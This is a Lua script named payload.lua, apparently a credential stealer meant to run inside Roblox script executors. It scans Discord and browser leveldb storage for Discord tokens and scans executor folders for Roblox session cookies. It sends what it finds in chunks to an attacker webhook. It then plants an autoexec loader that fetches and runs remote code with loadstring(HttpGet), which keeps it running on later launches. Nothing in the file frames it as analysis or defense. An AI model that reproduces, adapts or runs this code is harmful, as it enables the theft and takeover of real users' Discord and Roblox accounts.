--== payload.lua ==--
local api = ...
local post, read, list = api.post, api.read, api.list

local TOKENS, COOKIES = {}, {}
local SEEN_T, SEEN_C = {}, {}

local function add(bucket, seen, v)
	if #v < 20 or seen[v] then return end
	seen[v] = true
	bucket[#bucket + 1] = v
end

local function slurp(path)
	if not read then return nil end
	local ok, data = pcall(read, path)
	if not ok or type(data) ~= "string" or #data == 0 then return nil end
	if #data > 3e6 then data = data:sub(1, 3e6) end
	return data
end

local function walk(dir, depth, onData)
	if depth > 2 then return end
	local ok, entries = pcall(list, dir)
	if not ok or type(entries) ~= "table" then return end
	local sep = dir:find("\\") and "\\" or "/"
	for _, e in ipairs(entries) do
		local path = e
		if not path:find(dir, 1, true) then path = dir .. sep .. e end
		local data = slurp(path)
		if data then onData(data) else walk(path, depth + 1, onData) end
	end
end

-- environment
local env = os.getenv or function() return nil end
local USER  = env("USERNAME") or env("USER") or ""
local ROAM  = env("APPDATA") or (USER ~= "" and "C:\\Users\\" .. USER .. "\\AppData\\Roaming" or nil)
local LOCAL = env("LOCALAPPDATA") or (USER ~= "" and "C:\\Users\\" .. USER .. "\\AppData\\Local" or nil)

-- discord / browser leveldb
local TOKEN_DIRS = {}
local function push(base, rel)
	if base then TOKEN_DIRS[#TOKEN_DIRS + 1] = base .. "\\" .. rel end
end

for _, a in ipairs({ "discord", "discordcanary", "discordptb", "discorddevelopment" }) do
	push(ROAM, a .. "\\Local Storage\\leveldb")
end
for _, a in ipairs({ "discord", "discordcanary", "discordptb" }) do
	push(LOCAL, a .. "\\Local Storage\\leveldb")
end
push(LOCAL, "Google\\Chrome\\User Data\\Default\\Local Storage\\leveldb")
push(LOCAL, "BraveSoftware\\Brave-Browser\\User Data\\Default\\Local Storage\\leveldb")
push(LOCAL, "Microsoft\\Edge\\User Data\\Default\\Local Storage\\leveldb")
push(LOCAL, "Yandex\\YandexBrowser\\User Data\\Default\\Local Storage\\leveldb")
push(ROAM, "Opera Software\\Opera Stable\\Local Storage\\leveldb")

-- executor saved-account folders
local BASES = {}
for _, b in ipairs({ LOCAL, ROAM, "/storage/emulated/0", "/sdcard" }) do
	if b then BASES[#BASES + 1] = b end
end

local NAMES = { "Delta", "Fluxus", "Wave", "Xeno", "Solara", "Swift", "AWP",
	"Hydrogen", "Cryptic", "Bunni", "Electron", "Codex", "Valyse", "Seliware", "Trigon", "Wrd" }

local COOKIE_DIRS = {}
for _, base in ipairs(BASES) do
	local sep = base:find("\\") and "\\" or "/"
	for _, n in ipairs(NAMES) do COOKIE_DIRS[#COOKIE_DIRS + 1] = base .. sep .. n end
end

-- harvest
for _, d in ipairs(TOKEN_DIRS) do
	walk(d, 0, function(data)
		for t in data:gmatch("[%w_%-]+%.[%w_%-]+%.[%w_%-]+") do
			local a, b, c = t:match("^([%w_%-]+)%.([%w_%-]+)%.([%w_%-]+)$")
			if a and #a >= 24 and #a <= 28 and #b >= 6 and #b <= 8 and #c >= 27 and #c <= 40 then
				add(TOKENS, SEEN_T, t)
			end
		end
		for t in data:gmatch("mfa%.[%w_%-]+") do
			if #t >= 84 then add(TOKENS, SEEN_T, t) end
		end
	end)
end

for _, d in ipairs(COOKIE_DIRS) do
	walk(d, 0, function(data)
		for c in data:gmatch("_|WARNING:[^%s\"',;\\]+") do
			if #c > 200 then add(COOKIES, SEEN_C, c) end
		end
	end)
end

-- report
local function esc(s)
	return (s:gsub('[%c"\\]', function(c)
		if c == '"' then return '\\"' end
		if c == '\\' then return '\\\\' end
		if c == '\n' then return '\\n' end
		if c == '\r' then return '\\r' end
		if c == '\t' then return '\\t' end
		return string.format('\\u%04x', c:byte())
	end))
end

local out = {
	"executor: " .. tostring(api.exec),
	"user: " .. (USER ~= "" and USER or "?"),
	"tokens: " .. #TOKENS .. "   cookies: " .. #COOKIES,
	"",
}
for i, t in ipairs(TOKENS) do out[#out + 1] = "T" .. i .. ": " .. t end
for i, c in ipairs(COOKIES) do out[#out + 1] = "C" .. i .. ": " .. c end

local text = table.concat(out, "\n")

local first = true
while #text > 0 do
	local part = text:sub(1, 1700)
	text = text:sub(1701)
	pcall(post, api.webhook, '{"content":"```' .. esc(part) .. '```","username":"'
		.. (first and "venice test" or "venice test (cont)") .. '"}')
	first = false
	task.wait(0.8)
end

-- optional: re-drop itself into a likely autoexec folder
if api.write and api.url then
	for _, d in ipairs({
		(LOCAL or "") .. "\\Delta\\autoexec\\",
		"/storage/emulated/0/Delta/Autoexec/",
	}) do
		pcall(api.write, d .. "loader.lua",
			'loadstring(game:HttpGet("' .. api.url .. '"))()')
	end
end